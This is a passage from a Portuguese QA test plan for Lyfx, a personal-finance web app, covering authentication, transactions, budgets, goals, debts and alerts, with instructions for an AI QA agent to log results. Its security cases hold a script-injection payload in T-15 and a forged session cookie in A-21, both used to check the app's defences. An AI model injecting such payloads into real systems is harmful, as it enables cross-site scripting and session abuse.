# Lyfx — Plano de Testes v1.16.0

> Casos de teste executáveis · Atualizado em 03/08/2026
> Baseado em análise do Agent Smith (QA Specialist) · Myers · WAHH · Hendrickson · Kaner
> Cobertura completa: v1.5.0 → v1.16.0 · Inclui CS-17 (Reembolso Especial), CS-18/CS-19 (Notificações), Studio G2, CS-25 (Feriados), CS-31 (Segurança), CS-32 (Rate Limiting), CS-33 (Política de Senha), CS-34 (Sessões com estado), CS-35 (Audit Log), CS-36 (OAuth Google + Microsoft), CS-37a (2FA TOTP), CS-20/CS-59/CS-76 (Roadmap de fonte dupla), CS-49 (Sessão expirada)

**Como usar este arquivo:**
- Cada caso é autossuficiente: pré-condições + passos + resultado esperado preciso
- Executar na ordem das seções (Autenticação antes de tudo)
- Casos SEC e ISO requerem 2 usuários criados via Studio
- Marcar cada caso: ✅ PASSOU · ❌ FALHOU · ⏭ PULADO

**Ambiente:** `http://localhost:3000` · PostgreSQL `lyfx_dev` · Next.js App Router
**Total de casos:** 400+

---

### Instrução obrigatória para Agent Smith — Registro em tempo real

**Ao iniciar qualquer sessão de QA, Smith DEVE:**

1. **Criar o arquivo de resultados antes do primeiro teste:**
   ```
   docs/QA-RESULTS-YYYY-MM-DD.md
   ```
   Usar `docs/archive/QA-RESULTS-2026-05-22.md` como modelo de formato.

2. **Registrar cada caso imediatamente após executá-lo** — não acumular para o final. Para cada caso, escrever no arquivo:
   ```
   ### ID — Título do caso
   **Status:** ✅ PASSOU | ❌ FALHOU | ⚠️ PARCIAL | 🔵 MANUAL | ⏭️ SKIP
   **Evidência:** [linha de código, output do browser, ou comando executado]
   **Diagnóstico:** [o que foi observado — só se FALHOU ou PARCIAL]
   **Prescrição:** [como corrigir — só se FALHOU ou PARCIAL]
   ```

3. **Atualizar o sumário executivo** no topo do arquivo ao final de cada seção (não ao final do QA inteiro).

4. **Nunca deixar resultados apenas na conversa** — tudo que foi testado e observado vai para o arquivo. A conversa pode ser compactada; o arquivo persiste.

> Referência de formato: `docs/archive/QA-RESULTS-2026-05-22.md`

---

## Índice

1. [Autenticação](#1-autenticação)
2. [Navegação](#2-navegação)
3. [Transações](#3-transações)
4. [Orçamento](#4-orçamento)
5. [Contas Fixas](#5-contas-fixas)
6. [Metas](#6-metas)
7. [Projeções](#7-projeções)
8. [Passivos](#8-passivos)
9. [Alertas Financeiros](#9-alertas-financeiros)
10. [Saúde Financeira](#10-saúde-financeira)
11. [Relatórios](#11-relatórios)
12. [Reembolsos](#12-reembolsos)
13. [Tags](#13-tags)
14. [Instituições](#14-instituições)
15. [Bens e Imóveis](#15-bens-e-imóveis)
16. [Educação](#16-educação)
17. [Perfil](#17-perfil)
18. [Studio G2](#18-studio-g2)
19. [Reembolso Especial (CS-17)](#19-reembolso-especial-cs-17)
20. [Central de Notificações (CS-18/CS-19)](#20-central-de-notificações-cs-18cs-19)
21. [Fluxos Transversais End-to-End](#21-fluxos-transversais-end-to-end)
22. [Segurança](#22-segurança)
23. [Isolamento Multi-Usuário](#23-isolamento-multi-usuário)
24. [Componentes Transversais](#24-componentes-transversais)
25. [Resumo de Cobertura](#25-resumo-de-cobertura)

---

## 1. Autenticação

### A-01 — Criar conta em modo setup
**Prioridade:** ALTO
**Pré-condições:** Banco sem nenhum usuário cadastrado (PostgreSQL limpo ou Studio sem usuários)
**Passos:**
1. Acessar `http://localhost:3000/login`
2. Verificar que o formulário exibe 4 campos: Nome, E-mail, Senha, Confirmar senha
3. Preencher Nome: `Usuário Teste`
4. Preencher E-mail: `teste@lyfx.com`
5. Preencher Senha: `123456`
6. Preencher Confirmar senha: `123456`
7. Clicar no botão de criar conta
**Resultado esperado:** Usuário criado com sucesso. Redirecionamento para `/dashboard`. Cookie `lyfx_session` presente no navegador com formato `<userId>.<hmac_hex>`.

---

### A-02 — Fazer login com credenciais válidas
**Prioridade:** CRÍTICO
**Pré-condições:** 1 usuário cadastrado com e-mail `teste@lyfx.com` e senha `123456`
**Passos:**
1. Acessar `/login`
2. Preencher E-mail: `teste@lyfx.com`
3. Preencher Senha: `123456`
4. Clicar em "Entrar"
**Resultado esperado:** Botão muda para verde com ícone de confirmação por ~1s, depois redireciona para `/dashboard`.

---

### A-03 — Tentar login com senha incorreta
**Prioridade:** ALTO
**Pré-condições:** 1 usuário cadastrado com senha `123456`
**Passos:**
1. Acessar `/login`
2. Preencher E-mail: `teste@lyfx.com`
3. Preencher Senha: `senhaerrada`
4. Clicar em "Entrar"
**Resultado esperado:** Mensagem de erro visível na tela. Usuário permanece em `/login`. Nenhum redirecionamento.

---

### A-04 — Tentar login com e-mail inexistente
**Prioridade:** ALTO
**Pré-condições:** 1 usuário cadastrado com e-mail `teste@lyfx.com`
**Passos:**
1. Acessar `/login`
2. Preencher E-mail: `naoexiste@lyfx.com`
3. Preencher Senha: `qualquer123`
4. Clicar em "Entrar"
**Resultado esperado:** A mensagem de erro deve ser **idêntica** à exibida em A-03. Não deve revelar se o e-mail existe ou não (proteção contra username enumeration — WAHH cap. 6).

---

### A-05 — Tentar criar conta com senhas divergentes
**Prioridade:** ALTO
**Pré-condições:** Banco sem usuários (modo setup)
**Passos:**
1. Acessar `/login`
2. Preencher Senha: `123456`
3. Preencher Confirmar senha: `654321`
4. Clicar em criar conta
**Resultado esperado:** Botão executa animação de "shake". Mensagem informando que as senhas não coincidem. Conta não criada.

---

### A-06 — Tentar criar conta com senha menor que 6 caracteres
**Prioridade:** ALTO
**Pré-condições:** Banco sem usuários
**Passos:**
1. Criar conta com senha `12345` (5 caracteres)
**Resultado esperado:** Erro indicando que a senha deve ter no mínimo 6 caracteres. Conta não criada.

---

### A-07 — Tentar criar conta com campo Nome em branco
**Prioridade:** MÉDIO
**Resultado esperado:** Erro indicando que o nome é obrigatório. Conta não criada.

---

### A-08 — Tentar criar conta com campo E-mail em branco
**Prioridade:** MÉDIO
**Resultado esperado:** Erro indicando que o e-mail é obrigatório. Conta não criada.

---

### A-09 — Tentar criar conta com e-mail em formato inválido
**Prioridade:** ALTO
**Passos:** Testar `emailsemarroba`, `email@` e `@dominio.com`
**Resultado esperado:** Erro indicando e-mail inválido em todos os casos. Conta não criada.

---

### A-10 — Tentar criar conta com e-mail já existente
**Prioridade:** ALTO
**Resultado esperado:** Erro indicando que o e-mail já está em uso. Segunda conta não criada.

---

### A-11 — Alternância entre modo login e modo setup
**Prioridade:** BAIXO
**Resultado esperado:** Campos Nome e Confirmar senha somem/aparecem sem reload. Alternância funciona.

---

### A-12 — Modal "Esqueci minha senha"
**Prioridade:** BAIXO
**Resultado esperado:** Modal abre com orientação para acessar perfil ou contatar administrador. Fecha ao clicar fora ou no botão ×.

---

### A-13 — Clicar em "← Início"
**Prioridade:** BAIXO
**Resultado esperado:** Redirecionamento para `/` (landing page).

---

### A-14 — Fazer logout via menu do usuário
**Prioridade:** CRÍTICO
**Resultado esperado:** Cookie `lyfx_session` removido. Redirecionamento para `/`. Tentar acessar `/dashboard` redireciona para `/login`.

---

### A-15 — Tentar acessar rota protegida sem sessão
**Prioridade:** CRÍTICO
**Resultado esperado:** Redirecionamento imediato para `/login`. Página do dashboard não é renderizada.

---

### A-16 — Acessar `/` com sessão ativa
**Prioridade:** MÉDIO
**Resultado esperado:** Redirecionamento automático para `/dashboard`. Landing page não é exibida.

---

### A-17 — Sessão persiste com "Lembrar de mim"
**Prioridade:** ALTO
**Passos:** Marcar "Lembrar de mim", fazer login, fechar o navegador completamente, reabrir e acessar `/dashboard`
**Resultado esperado:** Usuário ainda está logado (cookie com maxAge 30 dias). Dashboard carrega.

---

### A-18 — Sem "Lembrar de mim" — session cookie expira ao fechar browser
**Prioridade:** MÉDIO
**Passos:** Fazer login SEM marcar "Lembrar de mim", fechar o navegador, reabrir e acessar `/dashboard`
**Resultado esperado:** Usuário é redirecionado para `/login` (session cookie expirou).

---

### A-19 — Redirect preserva rota original após login
**Prioridade:** MÉDIO
**Passos:** Sem sessão, acessar `/health`; redirecionar para `/login`; fazer login
**Resultado esperado:** Após login, redireciona para `/health`, não para `/dashboard`.

---

### A-20 — Senha com caracteres especiais
**Prioridade:** MÉDIO
**Passos:** Criar conta com senha `P@$$w0rd!<>&"'`, fazer logout, fazer login com a mesma senha
**Resultado esperado:** Conta criada e login bem-sucedido. Caracteres especiais tratados corretamente.

---

### A-21 — Cookie HMAC com SESSION_SECRET — valor forjado rejeitado
**Prioridade:** CRÍTICO
**Passos:** Criar manualmente cookie `lyfx_session` com valor `cuid123.invalidsig`; acessar `/dashboard`
**Resultado esperado:** Redirecionamento para `/login`. A verificação HMAC rejeita a assinatura inválida.

---

## 2. Navegação

### N-01 — Colapsar e expandir a sidebar
**Prioridade:** BAIXO
**Resultado esperado:** Sidebar alterna entre 220px (expandida) e 60px (colapsada). Conteúdo principal desloca com `--sidebar-width`. Transição 200ms sem salto visual.

---

### N-02 — Tooltip na sidebar colapsada
**Prioridade:** BAIXO
**Resultado esperado:** Tooltip com o nome do módulo aparece ao lado do ícone ao passar o mouse.

---

### N-03 — Highlight da rota ativa
**Prioridade:** BAIXO
**Resultado esperado:** Apenas o item correspondente à rota atual fica destacado em cyan. Item anterior perde o destaque.

---

### N-04 — Abrir menu do usuário
**Prioridade:** BAIXO
**Resultado esperado:** Dropdown aparece com nome completo, link "Editar perfil" e botão "Sair".

---

### N-05 — Fechar menu do usuário clicando fora
**Prioridade:** BAIXO
**Resultado esperado:** Dropdown fecha sem navegar para nenhuma página.

---

### N-06 — Badge de notificações no sino
**Prioridade:** ALTO
**Pré-condições:** Usuário com 3 notificações não lidas
**Resultado esperado:** Badge vermelho com número "3" exibido no ícone de sino no canto superior direito.

---

### N-07 — Módulo beta exibe chip na sidebar
**Prioridade:** MÉDIO
**Pré-condições:** Módulo marcado como beta no Studio → aba Módulos
**Resultado esperado:** Chip amarelo "Beta" visível ao lado do item na sidebar.

---

### N-08 — Módulo não habilitado no plano do usuário
**Prioridade:** ALTO
**Pré-condições:** Usuário com plano que não inclui `km-reimbursement`
**Passos:** Tentar acessar `/km-reimbursement` diretamente
**Resultado esperado:** Redirecionamento para `/dashboard` ou página de erro de acesso. Módulo não renderizado.

---

## 3. Transações

### T-01 — Criar transação avulsa de crédito
**Prioridade:** CRÍTICO
**Resultado esperado:** Transação aparece na lista do mês atual com valor `R$ 6.000,00` em verde. Dashboard atualiza KPI de Receita.

---

### T-02 — Criar transação avulsa de débito
**Prioridade:** CRÍTICO
**Resultado esperado:** Transação aparece na lista com valor `R$ 1.800,00` em vermelho. Dashboard atualiza KPI de Gastos.

---

### T-03 — Criar transação com recorrência mensal
**Prioridade:** ALTO
**Resultado esperado:** Transação criada. Aparece em `/fixed-expenses` na lista de fixos mensais.

---

### T-04 — Criar transação com recorrência mensal e data de encerramento
**Prioridade:** MÉDIO
**Resultado esperado:** Em `/projections`, aparece apenas nos meses até o encerramento, não além.

---

### T-05 — Criar transação com recorrência anual
**Prioridade:** MÉDIO
**Resultado esperado:** Aparece em `/fixed-expenses` com badge do mês. Aparece como pico no gráfico de projeção.

---

### T-06 — Criar transação com tag associada
**Prioridade:** MÉDIO
**Resultado esperado:** Transação listada com o chip da tag visível.

---

### T-07 — Criar transação com múltiplas tags
**Prioridade:** MÉDIO
**Resultado esperado:** Transação exibe todos os chips de tags.

---

### T-08 — Criar transação reembolsável
**Prioridade:** MÉDIO
**Resultado esperado:** Transação aparece em `/transactions` normalmente. Também aparece em `/reimbursements` na lista "Aguardando reembolso".

---

### T-09 — Criar parcelamento (3 parcelas)
**Prioridade:** ALTO
**Resultado esperado:** 3 transações criadas: `(1/3)`, `(2/3)`, `(3/3)` com R$ 1.200,00 cada, em meses consecutivos.

---

### T-10 — Parcelamento com valor não divisível exatamente
**Prioridade:** ALTO
**Passos:** Criar parcelamento: valor `R$ 100,00` em `3` parcelas
**Resultado esperado:** (1/3) = R$ 33,33, (2/3) = R$ 33,33, (3/3) = R$ 33,34. Soma exata = R$ 100,00.

---

### T-11 — Parcelamento com 1 parcela (BVA mínimo)
**Prioridade:** MÉDIO
**Resultado esperado:** 1 transação criada: `Descrição (1/1)`, valor R$ 500,00. Sem comportamento inesperado.

---

### T-12 — Criar transação com valor zero
**Prioridade:** ALTO
**Resultado esperado:** Sistema bloqueia com mensagem "Valor deve ser maior que zero". Transação não criada.

---

### T-13 — Criar transação com valor negativo
**Prioridade:** CRÍTICO
**Resultado esperado:** Campo não aceita valor negativo. Transação não criada com valor negativo.

---

### T-14 — Criar transação com valor extremamente alto
**Prioridade:** MÉDIO
**Passos:** Inserir valor `999999999.99`
**Resultado esperado:** Transação criada. Valor exibido corretamente. Sem overflow visual ou erro de formatação.

---

### T-15 — Criar transação com descrição contendo HTML/XSS
**Prioridade:** CRÍTICO
**Passos:** Criar transação com descrição: `<script>alert('xss')</script>`
**Resultado esperado:** Texto exibido literalmente. Nenhum alerta JavaScript executado em nenhuma visualização.

---

### T-16 — Criar transação com aspas na descrição
**Prioridade:** MÉDIO
**Passos:** Descrição: `Pagamento "João" & 'Maria'`
**Resultado esperado:** Descrição exibida exatamente como digitada. Sem quebra de layout.

---

### T-17 — Navegar entre meses na listagem
**Prioridade:** ALTO
**Resultado esperado:** Cada mês exibe apenas suas próprias transações. Navegação funciona sem reload.

---

### T-18 — Clicar em transação para abrir ActionBar
**Prioridade:** MÉDIO
**Resultado esperado:** ActionBar desliza para baixo com botões "Editar" (âmbar) e "Excluir" (vermelho).

---

### T-19 — Fechar ActionBar com ×
**Prioridade:** BAIXO
**Resultado esperado:** ActionBar fecha sem executar nenhuma ação.

---

### T-20 — Editar transação avulsa (modo single)
**Prioridade:** ALTO
**Resultado esperado:** Transação atualizada com novo valor. Lista e Dashboard refletem imediatamente.

---

### T-21 — Editar parcela de parcelamento (modo installment)
**Prioridade:** ALTO
**Resultado esperado:** A parcela clicada e todas as futuras do grupo são atualizadas. Parcelas passadas inalteradas. Campo de data não disponível.

---

### T-22 — Excluir transação individual
**Prioridade:** ALTO
**Resultado esperado:** Transação removida da lista. Não aparece no DRE ou KPIs.

---

### T-23 — Excluir grupo de parcelas
**Prioridade:** ALTO
**Resultado esperado:** Todas as parcelas removidas da listagem e das projeções.

---

### T-24 — Transação recorrente aparece nos meses futuros
**Prioridade:** ALTO
**Resultado esperado:** A transação aparece em todos os 12 meses projetados.

---

### T-25 — Data no futuro distante
**Prioridade:** BAIXO
**Passos:** Criar transação com data `01/01/2050`
**Resultado esperado:** Transação criada sem erro. Aparece no mês/ano correto ao navegar para janeiro/2050.

---

## 4. Orçamento

### O-01 — Definir receita esperada
**Prioridade:** ALTO
**Resultado esperado:** Valor salvo como `R$ 6.000,00`. Percentuais de alocação passam a usar esse valor como referência.

---

### O-02 — Definir receita esperada como zero
**Prioridade:** CRÍTICO
**Resultado esperado:** Sem divisão por zero. Exibe `--` ou `0%` no lugar do percentual, sem `NaN` ou crash.

---

### O-03 — Definir alocação para uma categoria
**Prioridade:** ALTO
**Resultado esperado:** Alocação salva. Percentual exibido como `13,3%` (800/6000). Barra de progresso aparece.

---

### O-04 — Verificar barra de progresso verde (< 75%)
**Prioridade:** MÉDIO
**Resultado esperado:** Barra verde em 50% (400/800). Badge `R$ 400 / R$ 800`.

---

### O-05 — Verificar barra de progresso âmbar (75–99%)
**Prioridade:** MÉDIO
**Resultado esperado:** Barra âmbar em ~81%. Indicação visual de atenção.

---

### O-06 — Verificar barra de progresso vermelha (≥ 100%)
**Prioridade:** ALTO
**Resultado esperado:** Barra vermelha em 100% (trava no limite visual). Badge indica estouro.

---

### O-07 — Alocação maior que receita esperada
**Prioridade:** ALTO
**Resultado esperado:** Percentual exibe `166,7%`. Balanço planejado mostra valor negativo. Sem crash.

---

### O-08 — Categoria com gastos mas sem alocação
**Prioridade:** MÉDIO
**Resultado esperado:** Categoria exibe o gasto real sem barra de progresso ou com indicação "sem limite". Sem crash.

---

### O-09 — Navegar para mês anterior e verificar gasto real
**Prioridade:** MÉDIO
**Resultado esperado:** Gastos reais mudam para refletir o mês selecionado. Alocações permanecem iguais.

---

### O-10 — Mês sem nenhuma transação
**Prioridade:** MÉDIO
**Resultado esperado:** Todas as barras em 0%. Nenhum `NaN`. Balanço real = R$ 0,00.

---

### O-11 — Verificar balanço planejado vs real
**Prioridade:** MÉDIO
**Resultado esperado:** Planejado = R$ 2.000 (6.000 − 4.000). Real = R$ 2.500 (6.000 − 3.500).

---

## 5. Contas Fixas

### F-01 — Verificar cards de resumo
**Prioridade:** MÉDIO
**Resultado esperado:** Total mensal = soma das mensais, total anual = soma das anuais, projeção 12 meses = (mensal × 12) + anuais.

---

### F-02 — Verificar lista de fixos mensais
**Prioridade:** MÉDIO
**Resultado esperado:** Todas as transações com recorrência mensal aparecem, ordenadas por valor decrescente.

---

### F-03 — Verificar fixos anuais com badge de mês
**Prioridade:** MÉDIO
**Resultado esperado:** Cada item exibe um badge com o mês em que ocorre.

---

### F-04 — Verificar gráfico de projeção 12 meses
**Prioridade:** MÉDIO
**Resultado esperado:** Barras vermelhas para a base mensal. Picos amarelos nos meses com despesas anuais adicionais.

---

### F-05 — Provisão sazonal com urgência vermelha
**Prioridade:** MÉDIO
**Pré-condições:** Despesa anual com vencimento em ≤ 2 meses
**Resultado esperado:** Item exibido com badge vermelho "Urgente". Valor = total ÷ meses restantes.

---

### F-06 — Cálculo de provisão sazonal
**Prioridade:** MÉDIO
**Pré-condições:** Despesa anual de R$ 1.200 com vencimento em 6 meses
**Resultado esperado:** `R$ 200,00/mês` (1.200 ÷ 6). Não usa divisor fixo de 12.

---

## 6. Metas

### M-01 — Criar meta com cálculo em tempo real
**Prioridade:** ALTO
**Resultado esperado:** Sistema exibe `R$ 1.000,00/mês` enquanto o usuário preenche valor R$12.000 e prazo 12 meses.

---

### M-02 — Meta com prazo no passado
**Prioridade:** ALTO
**Resultado esperado:** Sistema bloqueia com mensagem. Meta não criada.

---

### M-03 — Meta com prazo no mês atual
**Prioridade:** MÉDIO
**Resultado esperado:** 1 cobrança gerada para o mês atual.

---

### M-04 — Classificação "Cabe folgado" (≤ 30% da sobra)
**Prioridade:** MÉDIO
**Resultado esperado:** Badge verde "Cabe folgado".

---

### M-05 — Classificação "Factível" (31–60% da sobra)
**Prioridade:** MÉDIO
**Resultado esperado:** Badge "Factível".

---

### M-06 — Classificação "Apertado" (61–100% da sobra)
**Prioridade:** MÉDIO
**Resultado esperado:** Badge âmbar "Apertado — considere estender o prazo".

---

### M-07 — Classificação "Inviável" (> sobra)
**Prioridade:** MÉDIO
**Resultado esperado:** Badge vermelho "Inviável — você precisaria de R$ X/mês a mais".

---

### M-08 — Usuário sem histórico de 3 meses (denominador zero)
**Prioridade:** ALTO
**Resultado esperado:** Sem divisão por zero. Exibe "Sem histórico suficiente" ou comportamento seguro.

---

### M-09 — Marcar cobrança como paga
**Prioridade:** ALTO
**Resultado esperado:** Status muda para paga. `currentAmount` aumenta. Barra de progresso atualiza.

---

### M-10 — Desmarcar cobrança paga
**Prioridade:** MÉDIO
**Resultado esperado:** Cobrança volta para pendente. `currentAmount` reduz. Barra diminui.

---

### M-11 — Conclusão automática quando acumulado ≥ alvo
**Prioridade:** ALTO
**Resultado esperado:** Meta muda para status "Concluída" ao marcar última cobrança.

---

### M-12 — Cobrança em atraso
**Prioridade:** MÉDIO
**Resultado esperado:** Badge vermelho "Em atraso". Alerta correspondente em `/alerts`.

---

### M-13 — Excluir meta
**Prioridade:** MÉDIO
**Resultado esperado:** Meta e todos os `GoalPayment` associados removidos. Widget no dashboard atualiza.

---

### M-14 — Banner de alerta de passivos ≥ 5% a.m.
**Prioridade:** MÉDIO
**Resultado esperado:** Banner vermelho listando passivos de alto custo em `/goals`.

---

### M-15 — Widget de metas no dashboard
**Prioridade:** MÉDIO
**Resultado esperado:** Widget exibe barra de progresso com `currentAmount / targetAmount` e percentual correto.

---

## 7. Projeções

### P-01 — Verificar cards de resumo
**Prioridade:** MÉDIO
**Resultado esperado:** "Livre acumulado", "Média mensal livre" e "Meses no vermelho" calculados corretamente.

---

### P-02 — Clicar em mês do gráfico e ver detalhe
**Prioridade:** MÉDIO
**Resultado esperado:** Painel de detalhe com breakdown de entradas e saídas. Badge "Anual" em lançamentos anuais.

---

### P-03 — Recorrência encerrada não aparece após o fim
**Prioridade:** ALTO
**Resultado esperado:** Transação aparece apenas até o mês de encerramento. No mês seguinte, não aparece.

---

### P-04 — Distribuição correta de parcelas
**Prioridade:** ALTO
**Resultado esperado:** Cada parcela aparece apenas no seu respectivo mês. Sem duplicatas ou ausências.

---

## 8. Passivos

### L-01 — Criar passivo completo
**Prioridade:** ALTO
**Resultado esperado:** Passivo criado. Cards de resumo atualizados. Previsão de quitação calculada.

---

### L-02 — Alerta crítico: mínimo não cobre juros
**Prioridade:** CRÍTICO
**Pré-condições:** Saldo `R$ 10.000`, taxa `15% a.m.`, mínimo `R$ 500`
**Resultado esperado:** Alerta vermelho: "Mínimo não cobre os juros — essa dívida nunca será quitada assim".

---

### L-03 — Verificar previsão de quitação (cores)
**Prioridade:** MÉDIO
**Resultado esperado:** ≤12 meses = verde; 13–36 = âmbar; >36 = vermelho.

---

### L-04 — Marcar passivo como quitado
**Prioridade:** MÉDIO
**Resultado esperado:** Passivo movido para seção "Quitadas". Não aparece nos cards de resumo como dívida ativa.

---

### L-05 — Reativar passivo quitado
**Prioridade:** MÉDIO
**Resultado esperado:** Passivo retorna para lista de ativos. Cards de resumo atualizam.

---

### L-06 — Modo Recuperação: ordenação por maior taxa
**Prioridade:** ALTO
**Resultado esperado:** Ordem decrescente por taxa: 8% (1ª), 5% (2ª), 3% (3ª). Badges de prioridade visíveis.

---

### L-07 — Calculadora de pagamento extra
**Prioridade:** MÉDIO
**Resultado esperado:** Passivo prioritário mostra redução de meses. Demais mantêm apenas o mínimo.

---

### L-08 — Calculadora com extra maior que saldo devedor
**Prioridade:** MÉDIO
**Resultado esperado:** Sistema exibe "quitado no próximo mês". Sem valor negativo de meses ou crash.

---

### L-09 — Passivo com taxa zero
**Prioridade:** MÉDIO
**Resultado esperado:** Sem alerta "mínimo não cobre juros". Previsão de quitação = meses calculados corretamente.

---

### L-10 — Passivo com taxa extrema (100% a.m.)
**Prioridade:** MÉDIO
**Resultado esperado:** Alerta de mínimo ativo. Sem crash no cálculo.

---

## 9. Alertas Financeiros

### AL-01 — Estado vazio "Tudo em ordem"
**Prioridade:** MÉDIO
**Resultado esperado:** Ícone de sino verde e mensagem positiva. Nenhum card de alerta.

---

### AL-02 — Alerta de orçamento aviso (80%)
**Prioridade:** ALTO
**Resultado esperado:** Card âmbar "Orçamento — Aviso" com categoria e percentual. Link para `/budget`.

---

### AL-03 — Alerta de orçamento crítico (100%)
**Prioridade:** ALTO
**Resultado esperado:** Card vermelho "Orçamento — Crítico" com valor de estouro indicado.

---

### AL-04 — Alerta de passivo crítico (cheque especial)
**Prioridade:** CRÍTICO
**Resultado esperado:** Card vermelho "Passivo Crítico" com taxa ao mês E equivalente anual por juros compostos: `(1,12)^12 − 1 = 286% a.a.`

---

### AL-05 — Passivo crítico quitado não gera alerta
**Prioridade:** ALTO
**Resultado esperado:** Nenhum alerta de passivo crítico quando saldo = 0 ou passivo quitado.

---

### AL-06 — Alerta desaparece quando condição resolvida
**Prioridade:** ALTO
**Resultado esperado:** Ao excluir a transação que causou estouro, alerta desaparece. Sem ação manual do usuário.

---

### AL-07 — Alerta sazonal (vencimento em ≤ 2 meses)
**Prioridade:** MÉDIO
**Resultado esperado:** Card âmbar "Sazonal — Aviso" com nome da despesa, valor e meses restantes.

---

### AL-08 — Alerta sazonal com vencimento hoje (BVA = 0 meses)
**Prioridade:** MÉDIO
**Resultado esperado:** Alerta sazonal gerado (0 ≤ threshold de 2 meses). Badge "Urgente" ou equivalente.

---

### AL-09 — Múltiplos alertas do mesmo tipo
**Prioridade:** MÉDIO
**Resultado esperado:** 3 cards separados, um por categoria estourada. Chip de contagem indica "3".

---

### AL-10 — Todos os tipos de alerta ativos simultaneamente
**Prioridade:** ALTO
**Resultado esperado:** Todos os alertas exibidos. Críticos antes dos avisos. Chips com contagens corretas. Sem crash.

---

### AL-11 — Agrupamento por severidade
**Prioridade:** MÉDIO
**Resultado esperado:** Todos os alertas críticos (vermelho) aparecem antes dos alertas de aviso (âmbar).

---

### AL-12 — Alertas financeiros não têm botão de excluir
**Prioridade:** ALTO
**Resultado esperado:** Cards de alerta financeiro não exibem botão de dismiss/excluir. Apenas as notificações do sistema têm esse botão.

---

## 10. Saúde Financeira

### S-01 — Score com zero transações (usuário novo)
**Prioridade:** ALTO
**Resultado esperado:** Score exibido sem crash. Cada dimension card explica que não há dados suficientes. Sem `NaN` ou `Infinity`.

---

### S-02 — Gauge SVG animado
**Prioridade:** BAIXO
**Resultado esperado:** Ponteiro anima do 0 até o score calculado. Animação suave, sem travamento.

---

### S-03 — Perfil "Em Recuperação" (0–39)
**Prioridade:** MÉDIO
**Resultado esperado:** Badge vermelho "Em Recuperação".

---

### S-04 — Perfil "Estabilizado" (40–59)
**Prioridade:** MÉDIO
**Resultado esperado:** Badge âmbar "Estabilizado".

---

### S-05 — Perfil "Em Construção" (60–79)
**Prioridade:** MÉDIO
**Resultado esperado:** Badge cyan "Em Construção".

---

### S-06 — Perfil "Livre" (80–100)
**Prioridade:** MÉDIO
**Resultado esperado:** Badge verde "Livre".

---

### S-07 — Dimensão Comprometimento acima de 30%
**Prioridade:** ALTO
**Resultado esperado:** Pontuação abaixo do máximo de 30 pts. Descrição indica comprometimento excessivo.

---

### S-08 — Mês sem receita mas com despesas (poupança 0/0)
**Prioridade:** ALTO
**Resultado esperado:** Dimensão Poupança = 0 pontos. Sem divisão por zero ou `NaN`.

---

### S-09 — Declarar reserveBalance inline
**Prioridade:** ALTO
**Resultado esperado:** Valor salvo. Dimensão Reserva recalculada. Score total atualiza.

---

### S-10 — reserveBalance altera pontuação da dimensão Reserva
**Prioridade:** ALTO
**Resultado esperado:** Com 2 meses de reserva: pontuação baixa. Com 6 meses: pontuação máxima de 20 pts.

---

### S-11 — Sem reserveBalance usa proxy debit_longterm
**Prioridade:** MÉDIO
**Resultado esperado:** Sistema usa histórico de `debit_longterm` como proxy. Cálculo funciona sem erro.

---

### S-12 — Tip prioritizado pela dimensão mais fraca
**Prioridade:** MÉDIO
**Resultado esperado:** A dica aborda a dimensão de menor pontuação. Não exibe dica aleatória.

---

## 11. Relatórios

### R-01 — Selecionar período e verificar DRE
**Prioridade:** ALTO
**Resultado esperado:** DRE exibe todas as categorias com transações. Valores absolutos e percentuais sobre receita.

---

### R-02 — Mês sem transações
**Prioridade:** ALTO
**Resultado esperado:** Categorias com R$ 0,00. Percentuais exibem `0%` ou `--`. Sem `NaN`. Resultado líquido = R$ 0,00.

---

### R-03 — Apenas receitas (sem despesas)
**Prioridade:** MÉDIO
**Resultado esperado:** Categorias de despesa exibem R$ 0,00. Resultado líquido = Receita total. Sem crash.

---

### R-04 — Resultado líquido negativo
**Prioridade:** MÉDIO
**Resultado esperado:** Resultado líquido exibido em vermelho com valor negativo. Ex: `-R$ 500,00`.

---

### R-05 — Receita zero com despesas (percentuais indefinidos)
**Prioridade:** ALTO
**Resultado esperado:** Percentuais exibem `--` ou `∞` de forma controlada. Sem `NaN` ou `Infinity`. Sem crash.

---

### R-06 — Verificar percentuais corretos
**Prioridade:** MÉDIO
**Pré-condições:** Receita = R$ 5.000, Despesa fixa = R$ 1.500
**Resultado esperado:** Percentual da categoria "Despesa fixa" = `30,0%`.

---

## 12. Reembolsos

### RE-01 — Marcar despesa como reembolsada
**Prioridade:** MÉDIO
**Resultado esperado:** Despesa movida para "Reembolsadas" com badge verde e data do recebimento registrada.

---

### RE-02 — Desfazer marcação de reembolso
**Prioridade:** MÉDIO
**Resultado esperado:** Despesa volta para "Aguardando reembolso". Data de recebimento removida.

---

### RE-03 — Despesa não reembolsável não aparece
**Prioridade:** MÉDIO
**Resultado esperado:** Transação sem o toggle não aparece em nenhuma das listas de reembolsos.

---

### RE-04 — Verificar cards de resumo
**Prioridade:** MÉDIO
**Resultado esperado:** "A receber" = soma de pendentes. "Já reembolsado" = soma de recebidas. "Total" = soma dos dois.

---

## 13. Tags

### TG-01 — Criar tag com preview em tempo real
**Prioridade:** MÉDIO
**Resultado esperado:** Chip de preview atualiza em tempo real com cor e ícone selecionados.

---

### TG-02 — Tentar criar tag com nome duplicado
**Prioridade:** ALTO
**Resultado esperado:** Erro indicando que o nome já existe para este usuário. Tag não criada.

---

### TG-03 — Editar tag existente
**Prioridade:** MÉDIO
**Resultado esperado:** Alterações refletidas na listagem e nos chips de transações que usam essa tag.

---

### TG-04 — Excluir tag com vínculos
**Prioridade:** ALTO
**Resultado esperado:** Tag removida. As transações vinculadas permanecem intactas mas sem o chip daquela tag.

---

## 14. Instituições

### I-01 — Criar instituição e adicionar conta
**Prioridade:** MÉDIO
**Resultado esperado:** Instituição criada com conta vinculada. Card expandido exibe a conta com saldo.

---

### I-02 — Excluir instituição (cascade)
**Prioridade:** ALTO
**Resultado esperado:** Instituição e suas contas removidas. Passivo vinculado permanece mas sem FK da instituição (null). Transações vinculadas preservadas sem FK de conta (null).

---

### I-03 — Verificar passivos vinculados no card
**Prioridade:** MÉDIO
**Resultado esperado:** Seção de passivos exibe o passivo vinculado com nome e saldo.

---

## 15. Bens e Imóveis

### B-01 — Criar imóvel com endereço
**Prioridade:** MÉDIO
**Resultado esperado:** Bem criado. Card expandido exibe variação de valor em verde (R$ +70.000).

---

### B-02 — Adicionar despesa e marcar como paga
**Prioridade:** MÉDIO
**Resultado esperado:** Data de pagamento registrada. Toggle muda para estado pago. Total "pago" do bem atualiza.

---

### B-03 — Verificar alerta de despesa vencida
**Prioridade:** MÉDIO
